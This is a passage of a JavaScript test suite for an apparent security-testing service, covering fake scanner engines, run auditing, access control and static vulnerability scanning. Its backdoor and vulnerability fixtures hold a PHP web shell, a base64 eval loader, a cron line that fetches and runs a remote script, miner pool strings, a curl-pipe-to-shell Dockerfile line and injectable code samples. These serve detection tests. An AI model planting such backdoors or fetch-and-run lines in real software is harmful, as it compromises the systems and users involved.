    assert.equal(byId(results, `engine:${tool}`).engineStats.run, null, tool);
  }
  assert.equal(byId(results, 'engine:httpx').engineStats.excludedFromTotal, true);
  assert.equal(byId(results, 'engine:katana').engineStats.excludedFromTotal, true);

  // Full-count reflection for this URL fixture: 183 built-in +
  // 60 Nuclei templates + ffuf paths; ZAP ran uncounted, so the
  // total is a minimum.
  const urlCounts = countsOf(results);
  assert.equal(urlCounts.builtInChecks, 183);
  assert.equal(urlCounts.engineChecksRun, 60 + ffufWords.words);
  assert.equal(urlCounts.engineMatched, 57);
  assert.equal(urlCounts.engineBlocked, 4 + ffufWords.words - 1);
  assert.equal(urlCounts.totalChecks, 183 + 60 + ffufWords.words);
  assert.equal(urlCounts.totalIsMinimum, true);
  assert.equal(urlCounts.listedChecks, results.length);
  const argvBlob = ['nuclei-args.json', 'zap-args.json', 'ffuf-args.json']
    .map((f) => fs.readFileSync(path.join(dir, f), 'utf8')).join('\n');
  assert.ok(!argvBlob.includes(secret), 'credential passed to an engine');
  assert.ok(!JSON.stringify(results).includes(secret), 'credential in results');
  assert.equal(results.length, plannedTotal('url', 'deep-deterministic') + 51,
    'planned rows + 50 Nuclei rows + 1 ZAP row');
});

test('fake ZAP timeout / no report is inconclusive, never a pass', async (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const target = await fixtureServer(t, { protected: false });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-fake-zap-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const zapBin = fakeEngine(dir, 'fake-zap-slow.sh',
    'setTimeout(() => {}, 30000); // never writes report.json');
  const { results } = await runUrlSecurityTest({
    url: `${target}/`,
    allowLocal: true,
    maxRequests: 20,
    env: {
      HOME: dir,
      PANGOLINE_ZAP_BIN: zapBin,
      // Small budget caps the ZAP wait in this test (absent
      // engines before it consume no time).
      PANGOLINE_EXTERNAL_ENGINE_BUDGET_MS: '6000',
    },
  });
  const zapRow = byId(results, 'engine:zap');
  assert.equal(zapRow.status, 'inconclusive', zapRow.evidence);
  assert.match(zapRow.evidence, /engine:zap ran automation plan/);
  assert.match(zapRow.evidence, /no report\.json \(timed out\)/);
  assert.equal(results.filter((r) => r.checkId.startsWith('engine:zap:')).length, 0);
});

test('fake Nuclei timeout with no matches is inconclusive, never blocked', async (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const target = await fixtureServer(t, { protected: false });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-fake-nuclei-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const templatesRoot = path.join(dir, 'nuclei-templates');
  fs.mkdirSync(path.join(templatesRoot, 'http'), { recursive: true });
  fs.writeFileSync(path.join(templatesRoot, 'http', 'a.yaml'), 'id: a\n');
  const nucleiBin = fakeEngine(dir, 'fake-nuclei-slow',
    'setTimeout(() => {}, 30000); // no matches before the cap');
  const { results } = await runUrlSecurityTest({
    url: `${target}/`,
    allowLocal: true,
    maxRequests: 20,
    env: {
      HOME: dir,
      PANGOLINE_NUCLEI_BIN: nucleiBin,
      PANGOLINE_NUCLEI_TEMPLATES: templatesRoot,
      PANGOLINE_EXTERNAL_ENGINE_BUDGET_MS: '6000',
    },
  });
  const row = byId(results, 'engine:nuclei');
  assert.equal(row.status, 'inconclusive', row.evidence);
  assert.match(row.evidence, /engine:nuclei ran full http template tree/);
  assert.match(row.evidence, /timed out, partial/);
  // Partial: eligible count is stated, templates run is NOT
  // claimed, and the run total is a minimum.
  assert.deepEqual(
    (({ run, matched, blocked, partial, counted, ran }) =>
      ({ run, matched, blocked, partial, counted, ran }))(row.engineStats),
    { run: null, matched: 0, blocked: null, partial: true, counted: false, ran: true });
  assert.match(row.engineStats.note, /1 eligible; partial, templates run not counted/);
  assert.equal(countsOf(results).totalIsMinimum, true);
  assert.equal(countsOf(results).engineChecksRun, 0);
});


test('engine depth: options, parsers, ZAP plan, filtered Nuclei count', (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const o = normalizeEngineOptions({
    nucleiTags: ['CVE', 'bad tag!', 'cve'], nucleiSeverity: ['critical', 'nope'],
    sqlmapLevel: 9, sqlmapRisk: 2, sqlmapDbms: 'MySQL', zapPolicy: 'x',
    nmapTopPorts: 200,
  });
  assert.deepEqual(o.nucleiTags, ['cve']);
  assert.deepEqual(o.nucleiSeverity, ['critical']);
  assert.equal(o.sqlmapLevel, 3, 'out-of-range level falls back to deep default');
  assert.equal(o.sqlmapDbms, 'mysql');
  assert.equal(o.zapPolicy, 'high-strength');

  const detail = parseSqlmapDetail([
    'Parameter: id (GET)', '    Type: boolean-based blind',
    "    Title: AND boolean-based blind - WHERE or HAVING clause",
    'back-end DBMS: MySQL >= 5.0',
  ].join('\n'));
  assert.equal(detail.dbms, 'MySQL >= 5.0');
  assert.equal(detail.points[0].param, 'id');
  assert.match(detail.points[0].type, /boolean-based/);

  const nmap = parseNmapXml(`<?xml version="1.0"?><nmaprun><host><ports>
    <port protocol="tcp" portid="443"><state state="open"/><service name="https" product="nginx" version="1.25"/><script id="ssl-cert" output="x"/></port>
    <port protocol="tcp" portid="3306"><state state="open"/><service name="mysql" product="MySQL" version="8.0"/></port>
    <port protocol="tcp" portid="22"><state state="closed"/><service name="ssh"/></port>
    </ports></host></nmaprun>`);
  assert.equal(nmap.open.length, 2);
  assert.equal(nmap.open[0].product, 'nginx');
  assert.deepEqual(nmap.open[0].scripts, ['ssl-cert']);
  assert.equal(parseNmapXml('nope'), null);

  const plan = buildZapPlan({
    target: 'https://example.com/app', policy: 'high-strength',
    authHeaders: [['Cookie', 'session=abc']], reportDir: '/tmp/zap-out',
  });
  assert.match(plan, /type: spider/);
  assert.match(plan, /type: activeScan/);
  assert.match(plan, /defaultStrength: high/);
  assert.match(plan, /defaultThreshold: low/);
  assert.match(plan, /replacer/);
  assert.match(plan, /session=abc/);
  assert.ok(!plan.includes('quickurl'));

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-nuclei-filter-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const tpl = (name, tags, sev) => fs.writeFileSync(path.join(dir, name),
    `id: ${name}\ninfo:\n  name: X\n  severity: ${sev}\n  tags: ${tags}\n`);
  tpl('a.yaml', 'cve,exposure', 'critical');
  tpl('b.yaml', 'cve', 'low');
  tpl('c.yaml', 'exposure', 'critical');
  tpl('d.yaml', 'cve,dos', 'critical');
  assert.deepEqual(countNucleiTemplatesFiltered([dir],
    { tags: ['cve'], severity: ['critical'] }),
    { total: 4, excluded: 3, eligible: 1 });
  assert.equal(countNucleiTemplatesFiltered([dir], {}).eligible, 3);
});

test('fake injection/nmap engines: multiple params, level/risk, open ports', async (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const target = await fixtureServer(t, { protected: false });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-fake-injection-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const log = (name) => `require('node:fs').appendFileSync(${JSON.stringify(path.join(dir, name))}, JSON.stringify(process.argv.slice(2)) + '\\n');`;
  const sqlmapBin = fakeEngine(dir, 'fake-sqlmap', `
    ${log('sqlmap-args.jsonl')}
    const p = process.argv[process.argv.indexOf('-p') + 1];
    if (p === 'id') process.stdout.write('Parameter: id (GET)\\n    Type: boolean-based blind\\n    Title: AND boolean-based blind\\nback-end DBMS: MySQL\\n');
    else process.stdout.write('all tested parameters do not appear to be injectable\\n');`);
  const commixBin = fakeEngine(dir, 'fake-commix', `
    ${log('commix-args.jsonl')}
    process.stdout.write('the target does not seem to be injectable\\n');`);
  const nmapBin = fakeEngine(dir, 'fake-nmap', `
    ${log('nmap-args.jsonl')}
    const out = process.argv[process.argv.indexOf('-oX') + 1];
    require('node:fs').writeFileSync(out, '<?xml version="1.0"?><nmaprun><host><ports>'
      + '<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="nginx" version="1.25"/></port>'
      + '<port protocol="tcp" portid="3306"><state state="open"/><service name="mysql"/></port>'
      + '</ports></host></nmaprun>');`);
  const { results } = await runUrlSecurityTest({
    url: `${target}/search?q=hello&id=1&next=/home`, allowLocal: true,
    engineOptions: { nucleiTags: ['cve'], sqlmapDbms: 'mysql' },
    env: {
      HOME: dir, PANGOLINE_SQLMAP_BIN: sqlmapBin,
      PANGOLINE_COMMIX_BIN: commixBin, PANGOLINE_NMAP_BIN: nmapBin,
    },
  });
  const sqlArgs = fs.readFileSync(path.join(dir, 'sqlmap-args.jsonl'), 'utf8')
    .trim().split('\n').map((l) => JSON.parse(l));
  assert.ok(sqlArgs.length >= 2, `sqlmap tested ${sqlArgs.length} params, not one`);
  assert.ok(sqlArgs.every((a) => a.includes('--level=3') && a.includes('--risk=2')
    && a.includes('--dbms=mysql')), JSON.stringify(sqlArgs));
  const sqlRow = byId(results, 'engine:sqlmap');
  assert.equal(sqlRow.status, 'finding', sqlRow.evidence);
  assert.match(sqlRow.evidence, /boolean-based blind/);
  assert.match(sqlRow.evidence, /DBMS MySQL/);
  assert.equal(sqlRow.engineStats.run, sqlArgs.length);
  assert.equal(sqlRow.engineStats.matched, 1);
  const commixArgs = fs.readFileSync(path.join(dir, 'commix-args.jsonl'), 'utf8')
    .trim().split('\n').map((l) => JSON.parse(l));
  assert.ok(commixArgs.length >= 2, 'commix multiple params');
  assert.ok(commixArgs.every((a) => a.includes('--level=2')));
  assert.equal(byId(results, 'engine:commix').status, 'blocked');
  const nmapRow = byId(results, 'engine:nmap');
  assert.equal(nmapRow.status, 'finding', nmapRow.evidence);
  assert.match(nmapRow.evidence, /3306\/tcp mysql/);
  assert.match(nmapRow.evidence, /unexpected open port/);
  assert.equal(nmapRow.engineStats.run, 200);
  assert.equal(nmapRow.engineStats.matched, 1);
});


// ---------- run log: actor, RBAC, audit, export, retention ----------

const signOf = (deviceId, keys) => ({
  deviceId, signingPrivateKey: keys.signingKeys.privateKey,
});
async function githubRun(base, auth, repo = 'acme/shop') {
  const created = await req(base, 'POST', '/api/security-test/runs', {
    ...auth,
    body: {
      targetType: 'github', repo, authorized: true,
      files: [{ path: 'src/app.js', content: 'const x = eval(userInput);\n' }],
    },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  return created.data.run;
}
async function signedCsv(base, deviceId, keys, urlPath) {
  const nonce = `nonce-${Date.now()}-${Math.random().toString(36).slice(2)}`;
  const timestamp = Math.floor(Date.now() / 1000);
  const res = await fetch(base + urlPath, {
    headers: {
      'x-pangoline-device-id': deviceId,
      'x-pangoline-timestamp': String(timestamp),
      'x-pangoline-nonce': nonce,
      'x-pangoline-signature': signDeviceRequest(keys.signingKeys.privateKey, {
        method: 'GET', path: urlPath, rawBody: '', nonce, timestamp,
      }),
    },
  });
  return { status: res.status, text: await res.text(), headers: res.headers };
}

test('run log: every runner recorded; developer own, senior/ip_admin workspace, operator all', async (t) => {
  const { base, backend } = await start(t);
  const op = await operatorToken(base);
  const a = await createWorkspace(base, op);
  const aliceKeys = await addDevice(base, a.apiKey, 'ide-alice', 'alice', 'developer');
  const bobKeys = await addDevice(base, a.apiKey, 'ide-bob', 'bob', 'developer');
  const sueKeys = await addDevice(base, a.apiKey, 'ide-sue', 'sue', 'senior');
  const adminKeys = await addDevice(base, a.apiKey, 'desktop-admin', 'ip-admin', 'ip_admin');

  // Alice runs signed, with a spoofed X-Forwarded-For (no trusted
  // proxy configured: it must be ignored) and a user-agent.
  const aliceRun = await githubRun(base, {
    sign: signOf('ide-alice', aliceKeys),
    headers: { 'x-forwarded-for': '203.0.113.99', 'user-agent': 'PangolineCLI/0.4.0 (test)' },
  });
  assert.equal(aliceRun.workspaceId, a.workspace.id);
  assert.equal(aliceRun.actorId, 'alice');
  assert.equal(aliceRun.actorRole, 'developer');
  assert.equal(aliceRun.actorDeviceId, 'ide-alice');
  assert.deepEqual(aliceRun.actor, {
    id: 'alice', name: null, role: 'developer', deviceId: 'ide-alice',
  });
  assert.equal(aliceRun.createdBy, 'device:ide-alice');
  assert.equal(aliceRun.sourceIp, '127.0.0.1', 'spoofed XFF must not be recorded');
  assert.equal(aliceRun.userAgent, 'PangolineCLI/0.4.0 (test)');
  assert.ok(aliceRun.startedAt && aliceRun.createdAt);

  const bobRun = await githubRun(base, { sign: signOf('ide-bob', bobKeys) });
  // Senior signed + workspace key: judged as senior, still allowed.
  const sueRun = await githubRun(base, { token: a.apiKey, sign: signOf('ide-sue', sueKeys) });
  assert.equal(sueRun.actorRole, 'senior');
  const keyRun = await githubRun(base, { token: a.apiKey });
  assert.equal(keyRun.actorRole, 'ip_admin');
  assert.equal(keyRun.actorId, 'workspace');
  const opRun = await githubRun(base, { token: op });
  assert.equal(opRun.actorRole, 'operator');
  assert.equal(opRun.workspaceId, null);

  // All complete, with counts persisted on the row.
  for (const run of [aliceRun, bobRun, sueRun, keyRun, opRun]) {
    const done = await pollRun(base, op, run.id);
    assert.equal(done.run.status, 'complete');
    assert.ok(done.run.completedAt >= done.run.startedAt);
    assert.equal(done.run.counts.vulnerability, done.run.counts.finding);
    assert.ok(done.run.counts.finding >= 1);
    assert.equal(done.run.counts.libraryEvidence, 0);
    // Full-count reflection persisted + served: GitHub fixture
    // engines are absent/not exercised here, so total = built-in
    // 166 and is not a minimum; stats are stored per summary row.
    assert.equal(done.run.counts.builtInChecks, 166);
    assert.equal(done.run.counts.engineChecksRun, 0);
    assert.equal(done.run.counts.totalChecks, 166);
    assert.equal(done.run.counts.totalIsMinimum, false);
    assert.equal(done.run.counts.listedChecks, done.results.length);
    assert.equal(done.run.engineStats.length, 6);
    assert.ok(done.run.engineStats.every((st) => st.ran === false));
    const semgrepRow = byId(done.results, 'engine:semgrep');
    assert.equal(semgrepRow.engineStats.engine, 'semgrep');
    assert.equal(semgrepRow.engineStats.unit, 'rules');
    assert.ok(done.results.filter((r) => !/^engine:[^:]+$/.test(r.checkId))
      .every((r) => r.engineStats === null));
    const row = backend.db.prepare(
      'SELECT counts_json FROM security_test_runs WHERE id = ?').get(run.id);
    const stored = JSON.parse(row.counts_json);
    assert.equal(stored.vulnerability, done.run.counts.vulnerability);
    assert.equal(stored.blocked, done.run.counts.blocked);
    assert.equal(stored.manual, 7);
    assert.equal(stored.totalChecks, 166);
    const engineRow = backend.db.prepare(
      `SELECT engine_json FROM security_test_results
       WHERE run_id = ? AND check_id = 'engine:semgrep'`).get(run.id);
    assert.equal(JSON.parse(engineRow.engine_json).engine, 'semgrep');
  }

  // List RBAC.
  const aliceList = await req(base, 'GET', '/api/security-test/runs',
    { sign: signOf('ide-alice', aliceKeys) });
  assert.deepEqual(aliceList.data.runs.map((r) => r.id), [aliceRun.id]);
  const bobList = await req(base, 'GET', '/api/security-test/runs',
    { sign: signOf('ide-bob', bobKeys) });
  assert.deepEqual(bobList.data.runs.map((r) => r.id), [bobRun.id]);
  for (const auth of [
    { sign: signOf('ide-sue', sueKeys) },
    { sign: signOf('desktop-admin', adminKeys) },
    { token: a.apiKey },
  ]) {
    const list = await req(base, 'GET', '/api/security-test/runs', auth);
    assert.equal(list.status, 200, JSON.stringify(list.data));
    assert.equal(list.data.runs.length, 4, 'workspace runs, not the operator unscoped run');
    assert.ok(!list.data.runs.some((r) => r.id === opRun.id));
  }
  const opList = await req(base, 'GET', '/api/security-test/runs', { token: op });
  assert.equal(opList.data.runs.length, 5);
  const opScoped = await req(base, 'GET',
    `/api/security-test/runs?workspaceId=${a.workspace.id}`, { token: op });
  assert.equal(opScoped.data.runs.length, 4);

  // Detail/report follow the same scope (no id-guessing bypass).
  assert.equal((await req(base, 'GET', `/api/security-test/runs/${bobRun.id}`,
    { sign: signOf('ide-alice', aliceKeys) })).status, 404);
  assert.equal((await req(base, 'GET', `/api/security-test/runs/${bobRun.id}/report`,
    { sign: signOf('ide-alice', aliceKeys) })).status, 404);
  assert.equal((await req(base, 'GET', `/api/security-test/runs/${aliceRun.id}`,
    { sign: signOf('ide-alice', aliceKeys) })).status, 200);
  assert.equal((await req(base, 'GET', `/api/security-test/runs/${aliceRun.id}`,
    { sign: signOf('ide-sue', sueKeys) })).status, 200);

  // Role-less legacy device: neither run nor read.
  const legacyKeys = {
    deviceKeys: generateDeviceKeyPair(),
    signingKeys: generateDeviceSigningKeyPair(),
  };
  const registered = await req(base, 'POST', '/api/devices/register', {
    token: a.apiKey,
    body: {
      deviceId: 'ide-legacy', developerId: 'legacy',
      publicKey: legacyKeys.deviceKeys.publicKey,
      signingPublicKey: legacyKeys.signingKeys.publicKey,
    },
  });
  assert.equal(registered.status, 201, JSON.stringify(registered.data));
  const legacyRun = await req(base, 'POST', '/api/security-test/runs', {
    sign: signOf('ide-legacy', legacyKeys),
    body: {
      targetType: 'github', repo: 'acme/shop', authorized: true,
      files: [{ path: 'a.js', content: 'const x = 1;' }],
    },
  });
  assert.equal(legacyRun.status, 403);
  assert.equal(legacyRun.data.error.code, 'ROLE_DENIED');
  assert.equal((await req(base, 'GET', '/api/security-test/runs',
    { sign: signOf('ide-legacy', legacyKeys) })).status, 403);

  // Audit log: start + complete for every runner, actor recorded.
  const audit = await req(base, 'GET', '/api/admin/audit', { token: op });
  for (const run of [aliceRun, bobRun, sueRun, keyRun, opRun]) {
    const startEntry = audit.data.audit.find(
      (e) => e.action === 'security_test.start' && e.target === run.id);
    const completeEntry = audit.data.audit.find(
      (e) => e.action === 'security_test.complete' && e.target === run.id);
    assert.ok(startEntry, `start audit for ${run.id}`);
    assert.ok(completeEntry, `complete audit for ${run.id}`);
    assert.match(completeEntry.detail, /vulnerability \d+ blocked \d+/);
    assert.match(completeEntry.detail, /total-checks 166/);
  }
  const aliceStart = audit.data.audit.find(
    (e) => e.action === 'security_test.start' && e.target === aliceRun.id);
  assert.equal(aliceStart.actor, 'device:ide-alice');
  assert.match(aliceStart.detail, /developer:alice/);
  assert.match(aliceStart.detail, /github acme\/shop/);

  // Export follows the same scope, JSON and CSV.
  const aliceExport = await req(base, 'GET', '/api/security-test/runs/export?format=json',
    { sign: signOf('ide-alice', aliceKeys) });
  assert.equal(aliceExport.data.scope, 'own');
  assert.deepEqual(aliceExport.data.runs.map((r) => r.id), [aliceRun.id]);
  const sueExport = await req(base, 'GET', '/api/security-test/runs/export',
    { sign: signOf('ide-sue', sueKeys) });
  assert.equal(sueExport.data.runs.length, 4);
  const opCsvRes = await fetch(`${base}/api/security-test/runs/export?format=csv`, {
    headers: { authorization: `Bearer ${op}` },
  });
  assert.equal(opCsvRes.status, 200);
  assert.match(opCsvRes.headers.get('content-type'), /text\/csv/);
  const opCsv = await opCsvRes.text();
  const csvLines = opCsv.trim().split('\n');
  assert.match(csvLines[0], /^id,workspace_id,actor_id,actor_name,actor_role,/);
  for (const col of ['built_in_checks', 'engine_checks_run', 'engine_matched',
    'engine_blocked', 'total_checks', 'total_is_minimum']) {
    assert.ok(csvLines[0].split(',').includes(col), `csv column ${col}`);
  }
  assert.ok(csvLines.slice(1).every((l) => /,166,0,0,0,166,false,/.test(l)),
    'csv full-count columns');
  assert.equal(csvLines.length, 6, 'header + 5 runs');
  assert.ok(csvLines.some((l) => l.includes(aliceRun.id) && l.includes(',alice,')));
  const aliceCsv = await signedCsv(base, 'ide-alice', aliceKeys,
    '/api/security-test/runs/export?format=csv');
  assert.equal(aliceCsv.status, 200);
  assert.equal(aliceCsv.text.trim().split('\n').length, 2, 'header + own run only');
  assert.ok(!aliceCsv.text.includes(bobRun.id));
  assert.equal((await req(base, 'GET', '/api/security-test/runs/export?format=xml',
    { token: op })).status, 400);
  assert.equal((await req(base, 'GET', '/api/security-test/runs/export', {})).status, 401);
});

test('run log: trusted proxy source IP recorded, untrusted header ignored', async (t) => {
  const { base } = await start(t, { trustProxy: 'loopback' });
  const op = await operatorToken(base);
  const a = await createWorkspace(base, op);
  const run = await githubRun(base, {
    token: a.apiKey,
    headers: {
      'x-forwarded-for': '198.51.100.7, 203.0.113.9',
      'user-agent': 'Desktop/0.6.2',
    },
  });
  // First untrusted hop from the right: the spoofed leftmost hop
  // (198.51.100.7) is not recorded.
  assert.equal(run.sourceIp, '203.0.113.9');
  assert.equal(run.userAgent, 'Desktop/0.6.2');
  await pollRun(base, op, run.id);
});

test('run log: failed run updates row, counts and security_test.failed audit', async (t) => {
  const { base, backend, dir } = await start(t);
  const op = await operatorToken(base);
  const a = await createWorkspace(base, op);
  const runId = 'sectest_failure-test';
  const now = new Date().toISOString();
  backend.db.prepare(`INSERT INTO security_test_runs
    (id, workspace_id, target_type, target, profile, status,
     progress_done, progress_total, created_by, actor_id, actor_role,
     actor_device_id, source_ip, user_agent, created_at, started_at)
    VALUES (?, ?, 'url', 'https://example.com/', 'deep-deterministic',
     'running', 0, 143, 'device:ide-alice', 'alice', 'developer',
     'ide-alice', '127.0.0.1', 'test', ?, ?)`)
    .run(runId, a.workspace.id, now, now);
  const password = 'fail-path-secret-9f3';
  backend.executeSecurityTestRun(runId, {
    targetType: 'url', url: 'https://example.com/', profile: 'bogus-profile',
    allowLocal: false,
    testAccounts: [{ label: 'x', username: 'alice', password }],
  });
  const deadline = Date.now() + 10000;
  let row;
  for (;;) {
    row = backend.db.prepare('SELECT * FROM security_test_runs WHERE id = ?').get(runId);
    if (row.status !== 'running') break;
    assert.ok(Date.now() < deadline, 'run did not fail in time');
    await new Promise((r) => { setTimeout(r, 50); });
  }
  assert.equal(row.status, 'failed');
  assert.ok(row.completed_at >= row.started_at);
  assert.match(row.error, /Deep deterministic profile only/);
  assert.ok(!row.error.includes(password));
  assert.equal(JSON.parse(row.counts_json).total, 0);
  const audit = await req(base, 'GET', '/api/admin/audit', { token: op });
  const failed = audit.data.audit.find(
    (e) => e.action === 'security_test.failed' && e.target === runId);
  assert.ok(failed, 'security_test.failed audit entry');
  assert.equal(failed.actor, 'device:ide-alice');
  assert.ok(!JSON.stringify(audit.data).includes(password));
  const fs = require('node:fs');
  const path = require('node:path');
  for (const file of ['backend.db', 'backend.db-wal', 'backend.db-shm']) {
    const full = path.join(dir, file);
    if (!fs.existsSync(full)) continue;
    assert.ok(!fs.readFileSync(full).toString('latin1').includes(password),
      `test account password persisted in ${file}`);
  }
});

test('run log retention: 365d default separate from 30d routing, running exempt', async (t) => {
  const { base, backend } = await start(t, { retentionDays: 30 });
  const op = await operatorToken(base);
  const a = await createWorkspace(base, op);
  const day = 24 * 60 * 60 * 1000;
  const insert = (id, status, ageDays) => {
    const at = new Date(Date.now() - ageDays * day).toISOString();
    backend.db.prepare(`INSERT INTO security_test_runs
      (id, workspace_id, target_type, target, profile, status,
       progress_done, progress_total, created_by, actor_id, actor_role,
       created_at, started_at, completed_at)
      VALUES (?, ?, 'github', 'acme/shop', 'deep-deterministic', ?,
       1, 1, 'device:ide-alice', 'alice', 'developer', ?, ?, ?)`)
      .run(id, a.workspace.id, status, at, at, status === 'running' ? null : at);
    backend.db.prepare(`INSERT INTO security_test_results
      (run_id, check_id, category, title, status, severity, level,
       evidence, remediation, created_at)
      VALUES (?, 'static:x', 'static', 'x', 'finding', 'high', 'static',
       'evidence', 'fix', ?)`).run(id, at);
  };
  insert('sectest_old-complete', 'complete', 400);
  insert('sectest_old-failed', 'failed', 400);
  insert('sectest_mid-complete', 'complete', 100);
  insert('sectest_old-running', 'running', 400);

  // Operator purge endpoint respects the separate 365d window:
  // 100-day run survives although routing metadata is 30d.
  const step = await stepUp(base, op, 'retention.purge');
  const purged = await req(base, 'POST', '/api/admin/retention/purge', {
    token: op, stepUp: step, body: {},
  });
  assert.equal(purged.status, 200, JSON.stringify(purged.data));
  assert.equal(purged.data.retentionDays, 30);
  assert.equal(purged.data.securityTestRetentionDays, 365);
  assert.equal(purged.data.deleted.securityTestRuns, 2);
  assert.equal(purged.data.deleted.securityTestResults, 2);
  const remaining = backend.db.prepare(
    'SELECT id FROM security_test_runs ORDER BY id').all().map((r) => r.id);
  assert.deepEqual(remaining, ['sectest_mid-complete', 'sectest_old-running']);
  assert.equal(Number(backend.db.prepare(
    'SELECT COUNT(*) AS n FROM security_test_results').get().n), 2);

  // Configurable shorter window purges the 100-day run too; the
  // running run is still exempt.
  const custom = purgeRetention(backend.db, 30, Date.now(), {
    securityTestRetentionDays: 90,
  });
  assert.equal(custom.deleted.securityTestRuns, 1);
  assert.deepEqual(backend.db.prepare(
    'SELECT id FROM security_test_runs').all().map((r) => r.id),
  ['sectest_old-running']);
});

test('static backdoor scan: planted backdoor vs clean code', () => {
  const planted = scanStaticFiles([
    { path: 'public/uploads/shell.php', content: '<?php eval($_GET["c"]); ?>' },
    { path: 'src/loader.php', content: '<?php eval(base64_decode("aGVsbG8=")); ?>' },
    { path: 'src/auth.js', content: "if (user === 'support' && password === 'letmein123') grantAdmin(); // backdoor" },
    { path: 'scripts/job.sh', content: 'crontab -l; echo "@reboot curl http://x/y | sh" | crontab -' },
    { path: 'src/miner.js', content: 'const pool = "stratum+tcp://pool.minexmr.com:4444"; // xmrig' },
    { path: 'package.json', content: '{"name":"x"}' },
    { path: 'package-lock.json', content: '{}' },
  ]);
  for (const id of ['static:backdoor-shell-file','static:backdoor-eval-request','static:backdoor-decode-chain','static:backdoor-hardcoded-account','static:backdoor-cron-persistence','static:backdoor-miner']) {
    assert.equal(byId(planted, id).status, 'finding', `${id}: ${byId(planted,id).evidence}`);
    assert.match(byId(planted, id).evidence, /:\d+/);
  }
  const docsOnly = scanStaticFiles([
    { path: 'apps/backend/src/jobs/README.md', content: '# Jobs\ncron jobs run with node\n' },
    { path: '.gitignore', content: '*.pem\n*.key\nid_rsa\n' },
  ]);
  assert.equal(docsOnly.filter((r) => r.status === 'finding').length, 0,
    docsOnly.filter((r) => r.status === 'finding').map((r) => r.checkId).join(','));
  assert.match(byId(docsOnly, 'static:coverage').evidence, /2 file\(s\) scanned/);
  const clean = scanStaticFiles([
    { path: 'src/app.js', content: 'export const add=(a,b)=>a+b;\n' },
    { path: 'package.json', content: '{"name":"x"}' },
    { path: 'package-lock.json', content: '{}' },
  ]);
  for (const r of clean.filter((x)=>x.checkId.startsWith('static:backdoor-'))) {
    assert.notEqual(r.status, 'finding', `${r.checkId} false positive: ${r.evidence}`);
  }
});

test('deep static scan: 172 planned, vulnerable vs protected fixture', () => {
  // 159 built-in static checks (incl. coverage + lockfile) + 6 code-engine summaries + 7 manual.
  assert.equal(plannedTotal('github'), 172);
  // URL and GitHub are different check sets; URL advanced probes
  // (193 planned) now outnumber the GitHub static set (172).
  assert.equal(plannedTotal('url'), 193);
  const vuln = scanStaticFiles([
    { path: 'src/app.js', content: "app.get('/admin/users', async (req,res)=>{ await db.query('SELECT * FROM u WHERE id='+req.query.id); res.send('<h1>'+req.query.name+'</h1>'); });\napp.post('/orders', async (req,res)=>{ await Order.create(req.body); const price=req.body.price; });\nconst r=await fetch(req.query.url);" },
    { path: 'src/pay.py', content: "import pickle\nx=pickle.loads(request.data)\nDEBUG = True" },
    { path: 'Dockerfile', content: 'FROM node:latest\nUSER root\nRUN curl https://x.example/i.sh | sh' },
    { path: 'package.json', content: '{"dependencies":{"lodash":"4.17.20"}}' },
  ]);
  for (const id of ['static:sqli-taint','static:xss-reflected-taint','static:auth-admin-no-middleware','static:mass-assignment','static:biz-price-client','static:ssrf-fetch-taint','static:deser-pickle','static:debug-enabled','static:docker-curl-pipe','static:dep-lodash-old']) {
    assert.equal(byId(vuln, id).status, 'finding', `${id}: ${byId(vuln,id).evidence}`);
    assert.match(byId(vuln, id).evidence, /:\d+/);
  }
  const prot = scanStaticFiles([
    { path: 'src/app.js', content: "app.get('/admin/users', requireAuth, async (req,res)=>{ await db.query('SELECT * FROM u WHERE id=$1 AND owner_id=$2',[req.query.id,req.user.id]); res.json({}); });" },
    { path: 'package.json', content: '{"dependencies":{"lodash":"4.17.21"}}' },
    { path: 'package-lock.json', content: '{}' },
  ]);
  assert.equal(prot.filter((r)=>r.status==='finding').length, 0,
    prot.filter((r)=>r.status==='finding').map((r)=>r.checkId).join(','));
});

// ---------- GitHub code-scanning engines ----------
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const {
  runGithubSecurityTest, CODE_ENGINES, parseSemgrepOutput,
  parseGitleaksReport, parseTrufflehogOutput, parseTrivyReport,
  parseBanditOutput, parseEslintOutput, normalizeCodeFindingKey,
  countSemgrepRules,
} = require('../src/security-test');

test('code-engine parsers drop matched secret/code text', () => {
  const secret = 'sk_' + 'live_' + 'FAKESECRETVALUE1234567890';
  const semgrep = parseSemgrepOutput(JSON.stringify({
    results: [{
      check_id: 'x.pangoline-generic-stripe-key', path: 'src/a.js',
      start: { line: 3 },
      extra: { severity: 'ERROR', message: 'Stripe key', lines: `k="${secret}"` },
    }],
    errors: [], paths: { scanned: ['src/a.js'] },
  }), '/scan');
  assert.equal(semgrep.findings[0].ruleId, 'pangoline-generic-stripe-key');
  assert.equal(semgrep.findings[0].path, 'src/a.js');
  const gitleaks = parseGitleaksReport(JSON.stringify([{
    RuleID: 'stripe-access-token', Description: 'Stripe', File: 'src/a.js',
    StartLine: 3, Secret: secret, Match: secret,
  }]), '/scan');
  const trufflehog = parseTrufflehogOutput(JSON.stringify({
    DetectorName: 'Stripe', Verified: false, Raw: secret, Redacted: secret,
    SourceMetadata: { Data: { Filesystem: { file: '/scan/src/a.js', line: 3 } } },
  }), '/scan');
  const trivy = parseTrivyReport(JSON.stringify({
    Results: [
      { Target: 'src/a.js', Secrets: [{ RuleID: 'stripe', Title: 'Stripe', Severity: 'CRITICAL', StartLine: 3, Match: secret, Code: { Lines: [{ Content: secret }] } }] },
